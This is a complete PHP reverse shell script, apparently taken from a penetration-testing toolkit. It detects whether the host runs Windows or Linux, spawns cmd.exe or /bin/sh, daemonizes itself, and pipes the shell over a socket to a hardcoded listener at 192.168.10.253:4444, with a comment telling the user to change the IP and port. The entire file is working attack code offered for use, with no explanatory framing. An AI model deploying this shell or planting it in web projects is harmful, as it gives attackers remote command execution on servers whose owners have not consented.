<?php
// Copyright (c) 2020 Ivan Sincek
// Report bugs or suggestions to ivan.sincek@gmail.com
class Shell {
    private $addr  = null;
    private $port  = null;
    private $os    = null;
    private $shell = null;
    private $descriptorspec = array(
        0 => array('pipe', 'r'), // shell can read from stdin
        1 => array('pipe', 'w'), // shell can write to stdout
        2 => array('pipe', 'w')  // shell can write to stderr
    );
    private $buffer = 1024;
    private $cl = false;
    private $error = false;
    public function __construct($addr, $port) {
        $this->addr = $addr;
        $this->port = $port;
        if (stripos(php_uname(), 'windows') !== false) {
            $this->os = 'WINDOWS';
            $this->shell = 'cmd.exe';
        } else {
            $this->os = 'LINUX';
            $this->shell = '/bin/sh';
        }
    }
    public function run() {
        $this->detect();
        $this->daemonize();
        $this->debug("Detected OS: {$this->os}");
        $this->debug("Shell: {$this->shell}");
        $socket = fsockopen($this->addr, $this->port, $errno, $errstr, 30);
        if (!$socket) {
            $this->debug("Read: {$errno}: {$errstr}");
        } else {
            $this->debug("Connected to {$this->addr}:{$this->port}");
            $process = proc_open($this->shell, $this->descriptorspec, $pipes, null, null);
            if (!is_resource($process)) {
                $this->debug("Failed to spawn shell process");
            } else {
                stream_set_blocking($pipes[0], 0);
                stream_set_blocking($pipes[1], 0);
                stream_set_blocking($pipes[2], 0);
                stream_set_blocking($socket, 0);
                $this->debug("Spawned shell process");
                while (!feof($socket) && !feof($pipes[1])) {
                    $read_a = array($socket, $pipes[1], $pipes[2]);
                    $num_changed_sockets = stream_select($read_a, $write_a, $error_a, null);
                    if (in_array($socket, $read_a)) {
                        if ($this->cl) {
                            fwrite($pipes[0], fread($socket, $this->buffer));
                        } else {
                            fwrite($pipes[0], fread($socket, $this->buffer));
                        }
                    }
                    if (in_array($pipes[1], $read_a)) {
                        if ($this->cl) {
                            fwrite($socket, fread($pipes[1], $this->buffer));
                        } else {
                            fwrite($socket, fread($pipes[1], $this->buffer));
                        }
                    }
                    if (in_array($pipes[2], $read_a)) {
                        fwrite($socket, fread($pipes[2], $this->buffer));
                    }
                }
                fclose($pipes[0]);
                fclose($pipes[1]);
                fclose($pipes[2]);
                proc_close($process);
            }
            fclose($socket);
        }
    }
    private function detect() {
        $detected = true;
        if (function_exists('proc_open')) {
            $this->debug("Function proc_open() is available");
        } else {
            $this->debug("Function proc_open() is NOT available");
            $detected = false;
        }
        if (!$detected) {
            $this->error = true;
        }
    }
    private function daemonize() {
        $this->cl = false;
        if (function_exists('pcntl_fork')) {
            $pid = pcntl_fork();
            if ($pid == -1) {
                $this->debug("Daemonization failed");
                exit(1);
            } else if ($pid) {
                exit(0);
            }
            if (posix_setsid() == -1) {
                $this->debug("Daemonization failed");
                exit(1);
            }
            $this->cl = true;
        } else {
            $this->debug("Function pcntl_fork() is NOT available");
        }
    }
    private function debug($msg) {
        // echo $msg . "\n"; // Uncomment for debugging
    }
}
// CHANGE THIS IP AND PORT
$sh = new Shell('192.168.10.253', 4444);
$sh->run();
?>
